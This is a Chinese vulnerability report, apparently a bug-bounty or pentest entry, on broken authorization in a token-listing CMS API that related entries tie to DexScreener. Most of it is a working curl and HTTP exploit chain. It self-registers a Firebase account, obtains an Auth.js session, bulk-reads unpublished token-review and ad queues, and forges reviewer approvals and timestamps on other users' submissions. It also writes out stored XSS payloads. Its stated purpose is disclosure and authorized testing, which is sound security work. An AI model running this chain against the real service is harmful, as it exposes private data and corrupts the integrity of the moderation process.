# cms.<apex> /api/tokens：低权自注册会话可读写全量代币审核队列并伪造审核人/审核时间

## 结论
`/api/tokens`（CMS 后台审核队列，v1）与 `/api/v2/tokens`（公开 token 资料集）共用同一道鉴权：
**任意邮箱在 Firebase Identity Toolkit 自助注册 → Auth.js credentials 换来的 `authjs.session-token`**，
服务端对角色、邮箱域、资源归属、审核人身份均不做校验。

- 读面：持该会话 `GET /api/tokens?limit=1000&orderBy=createdAt&order=asc` → 200，1000 条提交
  （review.status 分布 997 pending / 3 approved），字段含 `creatorId`（提交者钱包地址）、`tokenDraftId`、`mint`、`review`。
- 广告面：持该会话 `GET /api/ads?status=pending&limit=200` → 200，27 条未公开 pending 投放
  （含 `impressionURL`、`usedImpressions`、`totalVisits`、逐日 impressions/visits）；匿名同请求 401。
- 写面：`POST /api/tokens/<chainId>%3A<address>` → 201，可覆盖任意他人提交的 `name/symbol/description/links`，
  并可写入任意 `review.status / review.reviewerId / review.reviewedAt`；v1/v2 均原样读回。
- 未复现脚本执行：`<img src=x onerror=…>` 与 `javascript:` 链接能原样落库，但公开侧仍受 React sanitizeURL 约束。

定性：无授权模型的认证读写面（BFLA + 跨主体 IDOR），影响 = 未公开数据泄露 + 审核流程/审计印记完整性破坏（Medium）。

## 前置条件
1. `cms.<apex>` 可达，`/api` 前缀被边缘（Cloudflare Access）豁免，直达源站 Express API。
2. 应用为 React Router v7 / Remix（`x-remix-response: yes`，`.data` 后缀可取单路由数据）。
3. 直连出网：平台记录代理对该站常 TLS EOF，必须 `curl --noproxy '*'` / `requests(trust_env=False)`。
4. 一个可弃邮箱即可，无邀请码/白名单/邮箱验证。

## 完整链路

### 0) 未认证取 Firebase API Key
```bash
curl -sS --noproxy '*' -D- 'https://cms.<apex>/Api/<任意>.data'
# 404 + x-remix-response: yes，turbo-stream body 中出现
# "DS_CMS_FIREBASE_API_KEY","<REDACTED_FIREBASE_API_KEY>"（每次现取，不要写死）
```

### 1) Firebase 自助注册（无邮箱验证）
```http
POST /v1/accounts:signUp?key=<REDACTED_FIREBASE_API_KEY> HTTP/1.1
Host: identitytoolkit.googleapis.com
Content-Type: application/json

{"email":"<throwaway@example.com>","password":"<random-strong-pass>","returnSecureToken":true}
```
→ 200 `{"idToken":"…","localId":"…"}`，`email_verified=false` 也被接受。

### 2) 换 CMS 会话（Auth.js / NextAuth credentials provider）
```bash
CSRF=$(curl -sS --noproxy '*' -c cj 'https://cms.<apex>/api/auth/csrf' | jq -r .csrfToken)
curl -sS -i --noproxy '*' -b cj -c cj -X POST \
  --data-urlencode "csrfToken=$CSRF" \
  --data-urlencode "email=<throwaway@example.com>" --data-urlencode "password=<random-strong-pass>" \
  --data-urlencode "callbackUrl=https://cms.<apex>/" \
  'https://cms.<apex>/api/auth/callback/credentials'
# → 302 + set-cookie: authjs.session-token=...（无角色/白名单校验）
curl -sS --noproxy '*' -b cj 'https://cms.<apex>/api/auth/session'   # 200 + user.email/firebaseUID
```

### 3) 读面 A：全量代币提交/审核队列
```bash
curl -sS --noproxy '*' -b cj \
  'https://cms.<apex>/api/tokens?limit=1000&orderBy=createdAt&order=asc' -o tokens_queue.json
jq '[.data[].review.status] | group_by(.) | map({(.[0]): length}) | add' tokens_queue.json
# 期望 200；本次实测 {"pending":997,"approved":3}，data 1000 条
jq '.data[0] | {id, name, symbol, creatorId, tokenDraftId, mint, review}' tokens_queue.json
```

### 4) 读面 B：未公开广告投放
```bash
curl -sS --noproxy '*' -b cj 'https://cms.<apex>/api/ads?status=pending&limit=200' -o ads_pending.json
jq '.data[0] | {impressionURL, usedImpressions, totalVisits, daily}' ads_pending.json
curl -sS -o /dev/null -w '%{http_code}\n' --noproxy '*' 'https://cms.<apex>/api/ads?status=pending&limit=200'  # 匿名 → 401
```

### 5) 写面：伪造审核结论 + 覆盖他人提交内容（先落盘快照）
```bash
ID='solana%3A<address>'
# 5.0 写前快照（回滚依据）
curl -sS --noproxy '*' -b cj "https://cms.<apex>/api/tokens/$ID" -o marker_before.json

# 5.1 伪造 review.status/reviewerId/reviewedAt
curl -sS -i --noproxy '*' -b cj -X POST "https://cms.<apex>/api/tokens/$ID" \
  -H 'Content-Type: application/json' \
  -d '{"review":{"status":"approved","reviewerId":"<forged-reviewer-id>","reviewedAt":"2000-01-01T00:00:00.000Z"}}'
# → 201
curl -sS --noproxy '*' -b cj "https://cms.<apex>/api/tokens/$ID"        | jq '.review'
curl -sS --noproxy '*' -b cj "https://cms.<apex>/api/v2/tokens/$ID"     | jq '.review'
# → 两处均读回 {"status":"approved","reviewedAt":"2000-01-01T00:00:00.000Z","reviewerId":"<forged>"}

# 5.2 覆盖可展示字段
curl -sS -i --noproxy '*' -b cj -X POST "https://cms.<apex>/api/tokens/$ID2" \
  -H 'Content-Type: application/json' \
  -d '{"name":"<marker>","symbol":"<MARKER>","description":"<marker> <img src=x onerror=window.__x=1>",
       "links":[{"label":"x","url":"javascript:window.__x=1"}]}'
# → 201，v1/v2 原样读回（含 javascript: 链接与 HTML 文本），但公开页未执行脚本

# 5.3 回滚（用 5.0 快照的原始 name/symbol/description/links/review 重放同接口）
```

## 判据与阴性对照（缺一不可）
| 动作 | 结果 | 说明 |
|---|---|---|
| 持会话 GET /api/tokens?limit=1000 | 200，1000 条含 creatorId/mint/review | 审核队列可被低权会话批量读 |
| 匿名同请求 | 401 | 读面确实受会话保护（不是公开集） |
| 持会话 GET /api/ads?status=pending | 200，27 条 impressions/visits/impressionURL | 未公开投放数据泄露 |
| 匿名 /api/ads?status=pending | 401 | 同上 |
| 持会话 POST /api/tokens/<他人 id> 写 review | 201 且 v1/v2 读回一致 | 审核结论/审计印记可伪造 |
| 同接口写 name/description/links | 201 且原样读回 | 他人提交可被整条覆盖 |
| 写前快照回滚后逐字段比对 | equal=True | 证明为可逆完整性篡改、测试可清理 |
| 浏览器打开公开详情页看 payload | 未执行脚本 | React sanitizeURL 生效，不能报 output encoding validation |

## 失败/误判的常见原因
1. 走平台代理 → 对该站 TLS EOF 或响应被改写，结论全错；一律 `--noproxy '*'`。
2. 资源 id 未做 URL 编码（`:` → `%3A`）→ 404，误判为接口不存在。
3. 没带 `authjs.session-token` → 401；不要把 401 当作端点缺失。
4. Firebase key 写死过期 → 每次从 `/Api/<rand>.data` 现取。
5. 只看到 201 就收工：必须回读 v1 **和** v2 两处，并做写前快照回滚。
6. 把落库的 `<img onerror>` / `javascript:` 当作已执行：公开侧 sanitize 仍生效，需浏览器实测才算。

## 操作红线
写面会真实改动生产审核数据与广告数据：先确认授权，落盘快照，一次只处理一条受控提交，
测完立即按快照回滚并记录 equal=True，不要批量改审核结论/投放状态。

## 关联条目
- 同目标 `/api/v2/tokens` DELETE 公开档案：`dexscreener-cms-apiv2-tokens-delete-lowpriv-session-no-role`
- 同目标 `/api/dexes` 软删除注册表：`dexscreener-cms-apidexes-delete-restore-registry-no-role`
- 同目标 Auth.js http origin 会话 Cookie：`dexscreener-cms-authjs-http-origin-nonsecure-session-cookie`